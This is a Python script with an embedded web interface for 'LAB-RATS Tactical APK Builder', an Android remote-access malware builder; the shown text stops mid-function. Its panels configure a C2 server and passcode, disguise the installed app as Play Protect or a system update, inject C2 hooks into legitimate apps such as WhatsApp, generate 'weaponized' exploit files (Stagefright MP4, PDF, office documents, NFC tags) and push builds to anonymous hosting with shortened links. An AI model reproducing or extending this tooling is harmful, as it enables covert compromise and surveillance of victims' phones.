#!/usr/bin/env python3
import http.server
import socketserver
import json
import os
import sys
import subprocess
import webbrowser
import threading
import urllib.parse
import re
import random
import string
import socket

def find_free_port(default_port=8000):
    for p in [default_port, 8080, 8888, 9090, 3000]:
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                if s.connect_ex(('localhost', p)) != 0:
                    return p
        except Exception:
            pass
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.bind(('', 0))
            return s.getsockname()[1]
    except Exception:
        return default_port

PORT = find_free_port(8000)
SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
PROJECT_DIR = os.path.dirname(SCRIPT_DIR)
OUTPUT_DIR = os.path.join(SCRIPT_DIR, "output")
LOG_FILE = os.path.join(SCRIPT_DIR, "build_log.txt")

if not os.path.exists(OUTPUT_DIR):
    os.makedirs(OUTPUT_DIR)

HTML_PAGE = """<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>LAB-RATS | TACTICAL APK BUILDER</title>
    <link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;700;900&display=swap" rel="stylesheet">
    <style>
        :root { --neon-cyan: #00f2ff; --neon-green: #39ff14; --neon-yellow: #ffff00; --neon-orange: #ff9d00; --danger: #ff3131; }
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body { font-size: 16px; background-color: #010406; background-image: radial-gradient(circle at 50% 0%, rgba(0, 242, 255, .05) 0, rgba(0, 168, 179, .02) 40%, transparent 80%), radial-gradient(circle at 0% 100%, rgba(0, 242, 255, .02) 0, transparent 50%), radial-gradient(circle at 100% 100%, rgba(0, 242, 255, .02) 0, transparent 50%), url("data:image/svg+xml,%3Csvg width='400' height='400' viewBox='0 0 400 400' xmlns='http://www.w3.org/2000/svg'%3E%3Cpath d='M0 40h400M0 80h400M0 120h400M0 160h400M0 200h400M0 240h400M0 280h400M0 320h400M0 360h400 M40 0v400M80 0v400M120 0v400M160 0v400M200 0v400M240 0v400M280 0v400M320 0v400M360 0v400' stroke='%2300f2ff' stroke-width='0.3' stroke-opacity='0.03'/%3E%3Crect x='150' y='150' width='100' height='100' rx='8' fill='%23030f14' stroke='%2300f2ff' stroke-width='1.2' stroke-opacity='0.22'/%3E%3Crect x='168' y='168' width='64' height='64' rx='4' fill='%2300f2ff' fill-opacity='0.02' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.18'/%3E%3Ccircle cx='162' cy='162' r='2' fill='%2300f2ff' fill-opacity='0.35'/%3E%3Cpath d='M165 150v-12M180 150v-12M195 150v-12M210 150v-12M225 150v-12 M165 250v12M180 250v12M195 250v12M210 250v12M225 250v12 M150 165h-12M150 180h-12M150 195h-12M150 210h-12M150 225h-12 M250 165h12M250 180h12M250 195h12M250 210h12M250 225h12' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.25'/%3E%3Crect x='30' y='30' width='50' height='50' rx='5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.18'/%3E%3Cpath d='M40 30v-8M55 30v-8M70 30v-8 M40 80v8M55 80v8M70 80v8 M30 40h-8M30 55h-8M30 70h-8 M80 40h8M80 55h8M80 70h8' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.2'/%3E%3Crect x='320' y='320' width='50' height='50' rx='5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.18'/%3E%3Cpath d='M330 320v-8M345 320v-8M360 320v-8 M330 370v8M345 370v8M360 370v8 M320 330h-8M320 345h-8M320 360h-8 M370 330h8M370 345h8M370 360h8' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.2'/%3E%3Cpath d='M165 138V80L135 50H0' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M180 138V95L150 65H10' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.11' stroke-dasharray='8,4'/%3E%3Cpath d='M195 138V70L225 40H400' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M210 138V100L250 60H380' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.11'/%3E%3Cpath d='M165 262V320L125 360H0' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M195 262V310L235 350H400' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M210 262V335L260 385H390' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.11' stroke-dasharray='10,5'/%3E%3Cpath d='M138 165H80L50 135V0' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M138 195H70L30 235V400' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M262 165H320L350 135V0' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M262 195H330L370 235V400' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M262 210H340L380 250V390' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.11' stroke-dasharray='6,3'/%3E%3Crect x='125' y='46' width='12' height='8' rx='2' fill='%2300f2ff' fill-opacity='0.05' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.22'/%3E%3Crect x='235' y='36' width='12' height='8' rx='2' fill='%2300f2ff' fill-opacity='0.05' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.22'/%3E%3Crect x='340' y='125' width='8' height='12' rx='2' fill='%2300f2ff' fill-opacity='0.05' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.22'/%3E%3Crect x='44' y='225' width='8' height='12' rx='2' fill='%2300f2ff' fill-opacity='0.05' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.22'/%3E%3Crect x='115' y='354' width='12' height='8' rx='2' fill='%2300f2ff' fill-opacity='0.05' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.22'/%3E%3Ccircle cx='135' cy='50' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='135' cy='50' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='225' cy='40' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='225' cy='40' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='350' cy='135' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='350' cy='135' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='50' cy='135' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='50' cy='135' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='125' cy='360' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='125' cy='360' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='235' cy='350' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='235' cy='350' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='370' cy='235' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='370' cy='235' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='30' cy='235' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='30' cy='235' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3C/svg%3E"); background-size: 100% 100%, 100% 100%, 100% 100%, 400px 400px; background-position: center, center, center, 0 0; background-attachment: fixed; color: #00f2ff; font-family: 'Orbitron', sans-serif; min-height: 100vh; padding: 18px; overflow-x: hidden; position: relative; }
        body::after { content: ""; position: fixed; top: -25%; left: -25%; width: 150vw; height: 150vh; pointer-events: none; z-index: 0; background: radial-gradient(ellipse at 30% 40%, rgba(0, 242, 255, .04), transparent 45%), radial-gradient(ellipse at 70% 60%, rgba(0, 120, 140, .03), transparent 50%), radial-gradient(ellipse at 45% 75%, rgba(2, 10, 16, .6), transparent 40%), radial-gradient(ellipse at 80% 25%, rgba(0, 242, 255, .03), transparent 35%), radial-gradient(ellipse at 20% 80%, rgba(0, 180, 200, .02), transparent 35%); filter: blur(30px); mix-blend-mode: screen; opacity: .95; animation: electrical-fire-smoke 20s ease-in-out infinite alternate; }
        @keyframes electrical-fire-smoke { 0% { transform: translate(0, 0) scale(1) rotate(0deg); opacity: .8; } 33% { transform: translate(4%, -3%) scale(1.08) rotate(2deg); opacity: .98; } 66% { transform: translate(-3%, 4%) scale(1.04) rotate(-1.5deg); opacity: .85; } 100% { transform: translate(2%, -2%) scale(1.09) rotate(2.5deg); opacity: .92; } }
        .window-container { max-width: 1000px; margin: 0 auto; background: rgba(4, 8, 12, 0.88); border: 1px solid var(--neon-cyan); border-radius: 14px; padding: 18px 22px; box-shadow: 0 0 50px rgba(0, 242, 255, 0.22); backdrop-filter: blur(10px); position: relative; }
        .window-header { display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 242, 255, 0.3); padding-bottom: 12px; margin-bottom: 15px; }
        .title-font { font-size: 1.55rem; font-weight: 900; letter-spacing: 2px; color: var(--neon-cyan); text-transform: uppercase; text-shadow: 0 0 15px rgba(0, 242, 255, 0.6); }
        .builder-body { display: flex; gap: 18px; align-items: stretch; min-height: 390px; }
        .sidebar-tabs { width: 210px; flex-shrink: 0; background: rgba(0, 0, 0, 0.5); border: 1px solid rgba(0, 242, 255, 0.3); border-radius: 10px; padding: 12px; display: flex; flex-direction: column; gap: 8px; }
        .tab-btn { padding: 9px 12px; color: #888; font-family: 'Orbitron', sans-serif; font-size: 0.72rem; font-weight: 700; border: 1px solid transparent; border-radius: 6px; cursor: pointer; transition: all 0.3s; text-transform: uppercase; letter-spacing: 0.8px; display: flex; align-items: center; gap: 8px; background: transparent; text-align: left; }
        .tab-btn:hover { color: var(--neon-cyan); background: rgba(0, 242, 255, 0.08); border-color: rgba(0, 242, 255, 0.2); }
        .tab-btn.active { color: #000 !important; background: var(--neon-cyan) !important; border-color: var(--neon-cyan) !important; box-shadow: 0 0 20px rgba(0, 242, 255, 0.6) !important; }
        .content-area { flex-grow: 1; background: rgba(0, 0, 0, 0.4); border: 1px solid rgba(0, 242, 255, 0.3); border-radius: 10px; padding: 18px; position: relative; }
        .panel { display: none; flex-direction: column; gap: 15px; }
        .panel.active { display: flex; }
        .card-box { border: 1px solid rgba(0, 242, 255, 0.3); border-radius: 10px; padding: 16px; background: rgba(4, 8, 12, 0.65); position: relative; }
        .card-box-title { position: absolute; top: -10px; left: 16px; background: #02080d; padding: 0 10px; font-family: 'Orbitron', sans-serif; font-size: 0.9rem; color: var(--neon-cyan); letter-spacing: 1.5px; text-transform: uppercase; font-weight: 700; }
        .field-group { display: flex; flex-direction: column; gap: 5px; width: 100%; }
        .field-group label { font-family: 'Orbitron', sans-serif; font-size: 0.68rem; color: #aaa; letter-spacing: 0.8px; }
        .field-group input, .field-group select { background: #000 !important; border: 1px solid rgba(0, 242, 255, 0.3) !important; color: #fff !important; padding: 9px 11px !important; border-radius: 6px !important; font-family: 'JetBrains Mono', monospace !important; font-size: 0.8rem !important; width: 100% !important; outline: none !important; }
        .field-group input:focus, .field-group select:focus { border-color: var(--neon-cyan) !important; box-shadow: 0 0 15px rgba(0, 242, 255, 0.3) !important; }
        .decoy-grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(110px, 1fr)); gap: 12px; margin-top: 10px; }
        .decoy-card { border: 1px solid rgba(0, 242, 255, 0.2); border-radius: 10px; padding: 10px 8px; background: rgba(0,0,0,0.4); display: flex; flex-direction: column; align-items: center; gap: 6px; cursor: pointer; transition: all 0.2s; }
        .decoy-card:hover { border-color: var(--neon-cyan); transform: translateY(-2px); }
        .decoy-card.selected { border-color: var(--neon-green) !important; background: rgba(57, 255, 20, 0.1) !important; box-shadow: 0 0 15px rgba(57, 255, 20, 0.3) !important; }
        .decoy-card img { width: 44px; height: 44px; object-fit: contain; border-radius: 8px; filter: drop-shadow(0 0 6px rgba(0,242,255,0.4)); }
        .decoy-card span { font-size: 0.68rem; color: #fff; text-align: center; font-weight: bold; line-height: 1.2; }
        .btn-action { background: rgba(0, 242, 255, 0.1); border: 1px solid var(--neon-cyan); color: var(--neon-cyan); padding: 9px 18px; font-family: 'Orbitron', sans-serif; font-size: 0.78rem; font-weight: 800; border-radius: 8px; cursor: pointer; letter-spacing: 1.2px; text-transform: uppercase; transition: all 0.3s; box-shadow: 0 0 15px rgba(0, 242, 255, 0.25); }
        .btn-action:hover { background: var(--neon-cyan); color: #000; box-shadow: 0 0 25px var(--neon-cyan); transform: translateY(-1px); }
        .btn-spinner { display: inline-block; width: 14px; height: 14px; border: 2px solid rgba(0, 242, 255, 0.3); border-top-color: var(--neon-cyan); border-radius: 50%; animation: spinLoader 0.75s linear infinite; margin-right: 8px; vertical-align: middle; }
        @keyframes spinLoader { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
        .progress-animated { background: linear-gradient(90deg, var(--neon-cyan), #39ff14, var(--neon-cyan)) !important; background-size: 200% 100% !important; animation: progressPulse 1.5s ease-in-out infinite !important; }
        @keyframes progressPulse { 0% { background-position: 0% 50%; } 50% { background-position: 100% 50%; } 100% { background-position: 0% 50%; } }
        .terminal-window { background: #000; border: 1px solid rgba(0, 242, 255, 0.3); border-radius: 8px; padding: 12px; font-family: 'JetBrains Mono', monospace; font-size: 0.78rem; color: var(--neon-green); height: 160px; overflow-y: auto; text-align: left; box-shadow: inset 0 0 15px rgba(0, 0, 0, 0.9); }
        .req-table { width: 100%; border-collapse: collapse; font-family: 'JetBrains Mono', monospace; font-size: 0.78rem; text-align: left; margin-top: 8px; }
        .req-table th { padding: 8px 10px; color: var(--neon-cyan); font-family: 'Orbitron', sans-serif; border-bottom: 1px solid rgba(0,242,255,0.3); }
        .req-table td { padding: 10px; border-bottom: 1px solid rgba(0,242,255,0.1); }
        .status-badge { padding: 3px 8px; border-radius: 5px; font-weight: bold; font-size: 0.68rem; display: inline-block; }
        .badge-pass { background: rgba(57, 255, 20, 0.15); color: var(--neon-green); border: 1px solid var(--neon-green); }
        .badge-fail { background: rgba(255, 49, 49, 0.15); color: var(--danger); border: 1px solid var(--danger); }
        .doc-text { font-family: 'JetBrains Mono', monospace; font-size: 0.78rem; color: #ccc; line-height: 1.5; }
        .doc-text h3 { font-family: 'Orbitron', sans-serif; color: var(--neon-cyan); margin: 12px 0 6px 0; font-size: 0.88rem; }
    </style>
</head>
<body>
    <!-- HEADER DASHBOARD BANNER ABOVE FRAME -->
    <div style="text-align: center; margin-bottom: 12px;">
        <img src="/header_dashboard.png" style="width: 100%; max-width: 620px; height: auto; object-fit: contain; filter: drop-shadow(0 0 15px rgba(0,242,255,0.4));" alt="LAB-RATS Header">
    </div>

    <div class="window-container">
        <div class="window-header">
            <div class="title-font">LAB-RATS | TACTICAL APK BUILDER</div>
            <div style="font-size: 0.75rem; color: #888; font-family: 'JetBrains Mono';">v1.6.0 HARDENED GUI</div>
        </div>

        <div class="builder-body">
            <!-- SIDEBAR TABS -->
            <div class="sidebar-tabs">
                <button class="tab-btn active" onclick="showTab('config', this)">1. C2 & App Config</button>
                <button class="tab-btn" onclick="showTab('decoy', this)">2. Decoy Identity</button>
                <button class="tab-btn" onclick="showTab('keystore', this)">3. Keystore Signing</button>
                <button class="tab-btn" onclick="showTab('binder', this)">4. Payload Binder</button>
                <button class="tab-btn" onclick="showTab('exploit', this)">5. Exploit Lab</button>
                <button class="tab-btn" onclick="showTab('reqs', this)">6. Requirements Check</button>
                <button class="tab-btn" onclick="showTab('doc', this)">7. Documentation & Guide</button>
                <button class="tab-btn" onclick="showTab('build', this)">8. Compile & Deliver</button>
            </div>

            <!-- CONTENT AREA -->
            <div class="content-area">
                <!-- 1. C2 & APP CONFIG TAB -->
                <div id="tab-config" class="panel active">
                    <div class="card-box">
                        <div class="card-box-title">C2 Server & Network Endpoint</div>
                        <div style="display: flex; flex-direction: column; gap: 12px; margin-top: 14px;">
                            <!-- Top Full-Width Row -->
                            <div class="field-group">
                                <label>C2 Webhook URL (Google Apps Script / Render / Cloud Server Endpoint)</label>
                                <input type="text" id="cfg-webhook" placeholder="https://your-c2-server.onrender.com">
                            </div>

                            <!-- Doubled-Up 2-Column Grid Below -->
                            <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 12px;">
                                <div class="field-group"><label>C2 Operator Access Passcode</label><input type="text" id="cfg-passcode" value="admin1337"></div>
                                <div class="field-group"><label>AES-256 Payload Encryption Key</label><input type="text" id="cfg-key" value="TacticalKey2026SecureGCM"></div>
                                <div class="field-group"><label>Target App Label (Display Name)</label><input type="text" id="cfg-app-name" value="Sympatico Utility"></div>
                                <div class="field-group"><label>Package Name (Application ID)</label><input type="text" id="cfg-pkg-name" value="com.android.sympatico.utility"></div>
                                <div class="field-group"><label>Version Name</label><input type="text" id="cfg-ver-name" value="2.1.7"></div>
                                <div class="field-group"><label>Min SDK API Level</label><input type="text" id="cfg-min-sdk" value="21"></div>
                            </div>
                        </div>
                    </div>
                </div>

                <!-- 2. DECOY IDENTITY TAB -->
                <div id="tab-decoy" class="panel">
                    <div class="card-box">
                        <div class="card-box-title">Decoy Identity Selection</div>
                        <p style="font-size:0.72rem; color:#aaa; margin-top:14px; font-family:monospace;">Select which stealth decoy persona the APK automatically transforms into upon installation on the target device:</p>
                        <div class="decoy-grid">
                            <div class="decoy-card selected" onclick="selectDecoy('1', this)">
                                <img src="/icons/playprotect.png" alt="Play Protect">
                                <span>1. Play Protect (Shield)</span>
                            </div>
                            <div class="decoy-card" onclick="selectDecoy('2', this)">
                                <img src="/icons/calculator.png" alt="Calculator">
                                <span>2. Calculator</span>
                            </div>
                            <div class="decoy-card" onclick="selectDecoy('3', this)">
                                <img src="/icons/weather.png" alt="Weather">
                                <span>3. Weather</span>
                            </div>
                            <div class="decoy-card" onclick="selectDecoy('4', this)">
                                <img src="/icons/system_update.png" alt="System Update">
                                <span>4. System Update</span>
                            </div>
                            <div class="decoy-card" onclick="selectDecoy('5', this)">
                                <img src="/icons/smart_tutor.png" alt="Smart Tutor">
                                <span>5. Smart Tutor</span>
                            </div>
                            <div class="decoy-card" onclick="selectDecoy('6', this)">
                                <img src="/icons/labrats_logo.png" alt="Lab-RATS Logo">
                                <span>6. Lab-RATS Original</span>
                            </div>
                            <div class="decoy-card" onclick="selectDecoy('7', this)">
                                <img src="/icons/android_system.png" alt="Sympatico Utility">
                                <span>7. Sympatico Utility (Unmasked)</span>
                            </div>
                        </div>
                        <input type="hidden" id="cfg-decoy-choice" value="1">
                    </div>
                </div>

                <!-- 3. KEYSTORE TAB -->
                <div id="tab-keystore" class="panel">
                    <div class="card-box">
                        <div class="card-box-title">Android Keystore Signing</div>
                        <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 15px; margin-top: 14px;">
                            <div class="field-group"><label>Keystore Key Alias</label><input type="text" id="cfg-alias" value="sympatico-utility"></div>
                            <div class="field-group"><label>Keystore Store & Key Password</label><input type="text" id="cfg-keystore-pass" value="123456"></div>
                        </div>
                    </div>
                </div>

                <!-- 4. PAYLOAD BINDER TAB -->
                <div id="tab-binder" class="panel">
                    <div class="card-box">
                        <div class="card-box-title">Payload Binder (Smali Injector)</div>
                        <p style="font-size:0.72rem; color:#aaa; margin-top:14px; font-family:monospace;">Bind Lab-RATS C2 payload directly into any legitimate third-party Android APK file (e.g. WhatsApp, Calculator, Games):</p>
                        <div style="display: flex; flex-direction: column; gap: 12px; margin-top: 12px;">
                            <div class="field-group"><label>Target Host APK File Name (in apk-builder/ or full path)</label><input type="text" id="cfg-target-apk" placeholder="e.g. target_app.apk"></div>
                            <button type="button" onclick="triggerBinder()" class="btn-action" style="align-self: flex-start; padding: 8px 18px; font-size: 0.75rem;">INJECT & BIND PAYLOAD</button>
                        </div>
                    </div>
                </div>

                <!-- 5. EXPLOIT LAB (WEAPONIZATION VECTORS) TAB -->
                <div id="tab-exploit" class="panel">
                    <div class="card-box">
                        <div class="card-box-title">Exploit Lab & Weaponization Vectors</div>
                        <p style="font-size:0.72rem; color:#aaa; margin-top:14px; font-family:monospace;">Generate weaponized delivery vectors (Stagefright MP4, PDF, ICS Calendar, NFC NDEF, Steganographic Images, DOCX, XLSX):</p>
                        <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 15px; margin-top: 14px;">
                            <div class="field-group">
                                <label>Vector Type</label>
                                <select id="cfg-exploit-type">
                                    <option value="mp4">Stagefright MP4 Video Payload</option>
                                    <option value="pdf">PDF Document Exploit Vector</option>
                                    <option value="ics">ICS Calendar Meeting Invite</option>
                                    <option value="dolby">Dolby Audio Exploit Vector</option>
                                    <option value="adb">Wireless ADB Remote Installer</option>
                                    <option value="vcf">VCF vCard Contact File Vector</option>
                                    <option value="ndef">NFC NDEF Tag Payload</option>
                                    <option value="stego">Steganographic Image Payload</option>
                                    <option value="pwa">PWA App Delivery Vector</option>
                                    <option value="docx">Word DOCX Exploit Document</option>
                                    <option value="xlsx">Excel XLSX Exploit Document</option>
                                    <option value="gif">Animated GIF Exploit Vector</option>
                                    <option value="privapp">OEM System Priv-App Vector</option>
                                </select>
                            </div>
                            <div class="field-group">
                                <label>Title / Extra Parameter (e.g. Document Title or Target IP)</label>
                                <input type="text" id="cfg-exploit-param" placeholder="e.g. Security_Audit or 192.168.1.50">
                            </div>
                        </div>
                        <button type="button" onclick="triggerExploitGen()" class="btn-action" style="margin-top:15px; padding: 8px 18px; font-size: 0.75rem;">GENERATE WEAPONIZED VECTOR</button>
                    </div>
                </div>

                <!-- 6. REQUIREMENTS CHECK TAB -->
                <div id="tab-reqs" class="panel">
                    <div class="card-box">
                        <div class="card-box-title">System Requirements & Build Tool Diagnostic</div>
                        <p style="font-size:0.72rem; color:#aaa; margin-top:4px; font-family:monospace;">Live system inspection of required build tools, SDK compilers, and environment dependencies:</p>
                        <table class="req-table">
                            <thead>
                                <tr>
                                    <th>SYSTEM COMPONENT</th>
                                    <th>STATUS</th>
                                    <th>VERSION / DETAILS</th>
                                </tr>
                            </thead>
                            <tbody id="reqs-table-body">
                                <tr><td colspan="3" style="color:#888; text-align:center;">Click 'RUN DIAGNOSTIC CHECK' below to inspect system dependencies...</td></tr>
                            </tbody>
                        </table>
                        <button type="button" onclick="runReqsCheck()" class="btn-action" style="margin-top:15px; padding: 8px 18px; font-size: 0.75rem;">RUN SYSTEM DIAGNOSTIC CHECK</button>
                    </div>
                </div>

                <!-- 7. DOCUMENTATION & USER GUIDE TAB -->
                <div id="tab-doc" class="panel">
                    <div class="card-box">
                        <div class="card-box-title">Tactical Command Documentation & User Guide</div>
                        <div class="doc-text">
                            <h3>1. Standard APK Build Flow</h3>
                            <p>Configures C2 Webhook URL, package names, decoy persona, and compiles a signed, release-ready APK package using Gradle and Android keytool.</p>

                            <h3>2. Stealth Decoy Identity Personas</h3>
                            <p>The app automatically transforms its icon, label, and launch behavior immediately upon target device installation. Available personas include Play Protect Shield, Calculator, Weather, System Update, Smart Tutor, and Unmasked Sympatico Utility.</p>

                            <h3>3. Payload Binder (Smali Injector)</h3>
                            <p>Injects Lab-RATS stealth C2 hooks directly into clean 3rd-party Android applications (e.g. WhatsApp, Games, System Utilities) without breaking original app functionality.</p>

                            <h3>4. Exploit Lab Weaponization Engine</h3>
                            <p>Generates standalone weaponized delivery vectors across 13 formats including Stagefright MP4s, malicious PDF documents, ICS calendar invites, NFC tags, and office documents.</p>

                            <h3>5. Environment Requirements</h3>
                            <p>Requires Java JDK 17 or 21, Android SDK, keytool, and gradlew. All dependencies can be verified under Tab 6 (Requirements Check).</p>
                        </div>
                    </div>
                </div>

                <!-- 8. BUILD & DELIVER TAB -->
                <div id="tab-build" class="panel">
                    <div class="card-box">
                        <div class="card-box-title">Compiler Engine</div>
                        <div style="display: flex; justify-content: space-between; align-items: center; margin-top: 8px;">
                            <div>
                                <div style="font-size:0.85rem; font-weight:bold; color:var(--neon-green);">READY TO COMPILE</div>
                                <div style="font-size:0.72rem; color:#888; font-family:monospace;">Gradle assembleRelease + Keytool APK Signing</div>
                            </div>
                            <button id="build-btn" onclick="startCompilation()" class="btn-action">BUILD APK</button>
                        </div>

                        <!-- Progress Bar -->
                        <div id="progress-bar-wrap" style="display:none; margin-top:15px; background:rgba(255,255,255,0.05); height:6px; border-radius:3px; overflow:hidden; border:1px solid rgba(0,242,255,0.3);">
                            <div id="progress-bar" style="width:0%; height:100%; background:var(--neon-cyan); transition:width 0.3s; box-shadow:0 0 15px var(--neon-cyan);"></div>
                        </div>

                        <!-- Terminal Output -->
                        <div style="margin-top:15px;">
                            <div style="font-size:0.68rem; color:#888; margin-bottom:5px; font-family:monospace;">BUILD LOG TERMINAL OUTPUT:</div>
                            <div id="term" class="terminal-window">> STANDBY: Click BUILD APK to start compilation...</div>
                        </div>

                        <!-- Cloud Delivery & Upload Box (Always Visible) -->
                        <div class="card-box" style="margin-top:15px;">
                            <div class="card-box-title">Cloud Delivery & Anonymous Hosting</div>
                            <p style="font-size:0.72rem; color:#aaa; font-family:monospace; margin-bottom:12px;">Upload compiled APKs to Litterbox (72h temporary hosting) and generate shortened delivery links:</p>
                            <div style="display:flex; gap:12px; align-items:center; flex-wrap:wrap;">
                                <a id="dl-btn" href="/output/app-release-signed.apk" class="btn-action" style="text-decoration:none; padding:8px 18px; font-size:0.75rem;">⬇️ DOWNLOAD SIGNED APK</a>
                                <button type="button" onclick="uploadCloud()" class="btn-action" style="padding:8px 18px; font-size:0.75rem; border-color:var(--neon-yellow); color:var(--neon-yellow);">☁️ UPLOAD TO LITTERBOX & SHORTEN LINK</button>
                            </div>
                            <div id="cloud-url-box" style="margin-top:10px; font-family:monospace; font-size:0.8rem; color:var(--neon-green); word-break:break-all;"></div>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <script>
        function showTab(name, btn) {
            document.querySelectorAll('.panel').forEach(p => p.classList.remove('active'));
            document.querySelectorAll('.tab-btn').forEach(b => b.classList.remove('active'));
            document.getElementById('tab-' + name).classList.add('active');
            btn.classList.add('active');
            if (name === 'reqs') runReqsCheck();
        }

        function selectDecoy(choice, card) {
            document.querySelectorAll('.decoy-card').forEach(c => c.classList.remove('selected'));
            card.classList.add('selected');
            document.getElementById('cfg-decoy-choice').value = choice;
        }

        function runReqsCheck() {
            const tbody = document.getElementById('reqs-table-body');
            tbody.innerHTML = '<tr><td colspan="3" style="color:var(--neon-cyan); text-align:center;">Running system diagnostics...</td></tr>';
            fetch('/api/check-reqs')
            .then(r => r.json())
            .then(data => {
                let html = '';
                for (const item of data) {
                    const badgeClass = item.pass ? 'badge-pass' : 'badge-fail';
                    const badgeText = item.pass ? '✓ READY' : '✗ MISSING';
                    html += `<tr>
                        <td style="color:#fff; font-weight:bold;">${item.name}</td>
                        <td><span class="status-badge ${badgeClass}">${badgeText}</span></td>
                        <td style="color:#aaa;">${item.details}</td>
                    </tr>`;
                }
                tbody.innerHTML = html;
            })
            .catch(() => {
                tbody.innerHTML = '<tr><td colspan="3" style="color:var(--danger); text-align:center;">Diagnostic check failed.</td></tr>';
            });
        }

        // Fetch current properties on page load
        window.addEventListener('DOMContentLoaded', () => {
            fetch('/api/config')
            .then(r => r.json())
            .then(data => {
                if (data.webhook) document.getElementById('cfg-webhook').value = data.webhook;
                if (data.passcode) document.getElementById('cfg-passcode').value = data.passcode;
                if (data.encryptionKey) document.getElementById('cfg-key').value = data.encryptionKey;
                if (data.appName) document.getElementById('cfg-app-name').value = data.appName;
                if (data.pkgName) document.getElementById('cfg-pkg-name').value = data.pkgName;
                if (data.verName) document.getElementById('cfg-ver-name').value = data.verName;
                if (data.minSdk) document.getElementById('cfg-min-sdk').value = data.minSdk;
                if (data.decoyChoice) {
                    document.getElementById('cfg-decoy-choice').value = data.decoyChoice;
                    const cards = document.querySelectorAll('.decoy-card');
                    const idx = parseInt(data.decoyChoice) - 1;
                    if (cards[idx]) selectDecoy(data.decoyChoice, cards[idx]);
                }
            })
            .catch(() => {});
        });

        let buildProgressTimer = null;

        function startCompilation() {
            const btn = document.getElementById('build-btn');
            const barWrap = document.getElementById('progress-bar-wrap');
            const bar = document.getElementById('progress-bar');
            const term = document.getElementById('term');

            btn.disabled = true;
            btn.innerHTML = '<span class="btn-spinner"></span> COMPILING APK...';
            btn.style.opacity = '0.85';
            barWrap.style.display = 'block';
            bar.classList.add('progress-animated');
            bar.style.width = '20%';
            term.innerHTML = '> INITIATING_BUILD_PROCESS...\n> Saving local.properties, build.gradle & strings.xml...\n';

            if (buildProgressTimer) clearInterval(buildProgressTimer);
            let currentProg = 20;
            buildProgressTimer = setInterval(() => {
                if (currentProg < 90) {
                    currentProg += Math.floor(Math.random() * 6) + 2;
                    bar.style.width = currentProg + '%';
                }
            }, 800);

            const payload = {
                webhook: document.getElementById('cfg-webhook').value,
                passcode: document.getElementById('cfg-passcode').value,
                encryptionKey: document.getElementById('cfg-key').value,
                appName: document.getElementById('cfg-app-name').value,
                pkgName: document.getElementById('cfg-pkg-name').value,
                verName: document.getElementById('cfg-ver-name').value,
